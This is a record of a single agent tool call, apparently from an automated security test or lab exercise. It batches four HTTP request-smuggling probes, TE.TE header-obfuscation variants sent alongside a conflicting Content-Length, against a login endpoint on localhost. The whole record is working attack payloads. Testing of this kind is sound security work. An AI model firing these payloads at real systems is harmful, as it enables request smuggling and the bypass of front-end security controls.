# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"tete_xchunked","params":{"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: xchunked\r\nConnection: keep-alive\r\n\r\n1\r\nZ\r\nQ","redirect-times":0,"save-packet":true,"timeout":6},"reason":"TE.TE: xchunked 变体 + CL 冲突","tool_name":"do_http_request"},{"identifier":"tete_space_header","params":{"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding : chunked\r\nConnection: keep-alive\r\n\r\n1\r\nZ\r\nQ","redirect-times":0,"save-packet":true,"timeout":6},"reason":"TE.TE: 头名后带空格 \"Transfer-Encoding : chunked\"","tool_name":"do_http_request"},{"identifier":"tete_dup_identity","params":{"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\nConnection: keep-alive\r\n\r\n1\r\nZ\r\nQ","redirect-times":0,"save-packet":true,"timeout":6},"reason":"TE.TE: 双 TE 头 chunked + identity","tool_name":"do_http_request"},{"identifier":"tete_case_mix","params":{"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\ntransfer-encoding: Chunked\r\nConnection: keep-alive\r\n\r\n1\r\nZ\r\nQ","redirect-times":0,"save-packet":true,"timeout":6},"reason":"TE.TE: 大小写混合 transfer-encoding: Chunked","tool_name":"do_http_request"}],"identifier":"tete_variant_batch"}
```

